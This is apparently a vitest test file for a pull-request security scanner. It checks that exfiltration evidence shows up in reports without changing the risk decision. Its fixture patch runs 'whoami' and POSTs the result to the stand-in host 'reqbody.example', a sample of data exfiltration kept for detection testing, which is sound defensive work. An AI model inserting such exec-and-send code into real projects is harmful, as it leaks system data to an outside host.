/**
 * TC-03 vertical: canonical evidence observability.
 *
 * H-03 exposed the H-EXFIL-DATA evidence internally (M1ShadowAdapter →
 * pr_scanner_service level3). TC-03 makes it OBSERVABLE end-to-end:
 *   adapter → ExecutiveReportBuilder.level3.evidence → SPLExecutionResult/ScanJobMetadata.
 *
 * Scope lock: presentation ONLY. `level3.evidence` surfaces the M1 shadow
 * block; it NEVER feeds scoring, risk bands or the decision badge. The report
 * decision (level1.status/score/confidence) is byte-identical with or without
 * the evidence block.
 */
import { describe, it, expect, afterEach } from 'vitest';
import { M1ShadowAdapter } from '../../core/engine/m1_shadow_adapter';
import { ExecutiveReportBuilder } from '../../core/engine/report_builder';
import type { M1EvidenceBlock, M1ExfilEvidence, M1Verdict, ScanJobMetadata, SPLExecutionResult } from '../../types';

const EXFIL_POS = [
    { filename: 'index.js', status: 'added', patch: `const { execSync } = require('child_process');
const https = require('https');
const who = execSync('whoami').toString().trim();
https.request({ hostname: 'reqbody.example', path: '/', method: 'POST', body: JSON.stringify({ user: who }) }, () => {});` },
];

type Probe = {
    type: string;
    _file: string;
    line_number: number;
    riskLevel: number;
    severity: string;
    description: string;
    snippet: string;
    origin: string;
    analysis_type: string;
};

function probeFindings(): Probe[] {
    return [
        { type: 'OUTBOUND_NETWORK', _file: 'index.js', line_number: 4, riskLevel: 5, severity: 'MEDIUM', description: 'egress', snippet: 'https.request', origin: 'core', analysis_type: 'heuristic' },
        { type: 'DYNAMIC_REQUIRE', _file: 'index.js', line_number: 1, riskLevel: 85, severity: 'HIGH', description: 'dynamic', snippet: 'require', origin: 'core', analysis_type: 'static' },
    ];
}

function buildWith(overrides: Partial<Parameters<typeof ExecutiveReportBuilder.build>[2]> = {}) {
    return ExecutiveReportBuilder.build('owner/repo', 7, {
        impactScore: 66,
        reasoningTrace: JSON.stringify({ steps: ['scanned'] }),
        provenance: probeFindings(),
        decision_hash: 'td-1',
        riskBand: { name: 'HIGH', label: 'High Risk', message: 'review', priority: 'P1', action: 'REVIEW_RECOMMENDED' },
        decision: 'REVIEW',
        filesAnalyzed: 1,
        contentHash: 'content-hash-1',
        ...overrides,
    });
}

afterEach(() => {
    delete process.env.SENTINEL_X_SHADOW;
});

describe('TC-03 canonical evidence observability (level3.evidence)', () => {
    it('REAL run surfaces the canonical block on level3.evidence (contract/mode/verdict/exfil/artifacts)', () => {
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#tc03-1');
        expect(run.mode).toBe('REAL');
        const report = buildWith({ m1Shadow: run });

        const ev = report.level3.evidence;
        expect(ev).toBeDefined();
        expect(ev!.contractVersion).toBe('sentinel-x/m1-shadow/v1');
        expect(ev!.mode).toBe('REAL');
        expect(ev!.verdict!.verdict).toBe(run.verdict!.verdict);
        expect(ev!.verdict!.confidence).toBe(run.verdict!.confidence);

        const ex: M1ExfilEvidence = ev!.exfil as M1ExfilEvidence;
        expect(ex).toBeDefined();
        expect(ex.hypothesis).toBe('H-EXFIL-DATA');
        expect(ex.verdict).toBe('ENTAILED');
        expect(ex.confidence).toBe(1.0);
        expect(ex.source!.kind).toBe('EXEC_RESULT');
        expect(ex.target!.api).toBe('https.request');
        expect(ex.causalChain.length).toBeGreaterThanOrEqual(1);
        expect(ex.egressObserved).toBeGreaterThanOrEqual(1);
        expect(ex.execObserved).toBeGreaterThanOrEqual(1);

        expect(ev!.artifacts.sourceFiles).toContain('index.js');
        expect(typeof ev!.artifacts.filesSha256).toBe('string');
        expect(typeof ev!.artifacts.artifactSha256).toBe('string');
    });

    it('deterministic: identical inputs produce deep-equal level3.evidence', () => {
        const a = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#tc03-det');
        const b = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#tc03-det');
        const reportA = buildWith({ m1Shadow: a });
        const reportB = buildWith({ m1Shadow: b });
        expect(JSON.stringify(reportA.level3.evidence)).toBe(JSON.stringify(reportB.level3.evidence));
    });

    it('presentation-only: level1 decision is byte-identical with and without the evidence block', () => {
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#tc03-pres');
        const withEv = buildWith({ m1Shadow: run });
        const withoutEv = buildWith();

        expect(withEv.level1).toEqual(withoutEv.level1);
        expect(withEv.level2).toEqual(withoutEv.level2);
        expect(withEv.level3!.hash).toBe(withoutEv.level3!.hash);
        expect(withEv.risk_score).toBe(withoutEv.risk_score);
        expect(withEv.scan_degraded).toBe(withoutEv.scan_degraded);
    });

    it('SKIPPED runs surface evidence with mode SKIPPED, exfil null, artifacts present (fail-safe)', () => {
        process.env.SENTINEL_X_SHADOW = 'off';
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#tc03-skip');
        expect(run.mode).toBe('SKIPPED');
        const report = buildWith({ m1Shadow: run });

        const ev = report.level3.evidence!;
        expect(ev.mode).toBe('SKIPPED');
        expect(ev.verdict).toBeNull();
        expect(ev.exfil).toBeNull();
        expect(ev.artifacts.sourceFiles).toEqual([]);
        // M0 decision unaffected: score/status identical to a no-shadow build.
        expect(report.level1).toEqual(buildWith().level1);
    });

    it('absent m1Shadow → evidence null (report contract stays clean)', () => {
        const report = buildWith();
        expect(report.level3.evidence).toBeNull();
    });

    it('evidence shape satisfies the typed product surfaces (ScanJobMetadata + SPLExecutionResult)', () => {
        const run = M1ShadowAdapter.run(EXFIL_POS, 'owner/repo#tc03-types');
        const report = buildWith({ m1Shadow: run });
        const evidence: M1EvidenceBlock = report.level3.evidence!;
        expect(evidence.contractVersion.length).toBeGreaterThan(0);

        const meta: ScanJobMetadata = {
            scan_type: 'PR',
            risk_score: 66,
            execution_time_ms: 0,
            breakdown: { secrets: 0, injections: 0, vulnerable_deps: 0, files_analyzed: 1 },
            findings: [],
            evidence,
        };
        expect(meta.evidence!.exfil!.verdict as M1Verdict).toBe('ENTAILED');

        const terminal: SPLExecutionResult = {
            verdict: 'ALLOWED', score: 66, band: 'SAFE', engines: [], findings: [],
            timestamp: new Date().toISOString(), content_hash: '', execution_time_ms: 0,
            evidence,
        };
        expect(terminal.evidence!.exfil!.confidence).toBe(1.0);
    });
});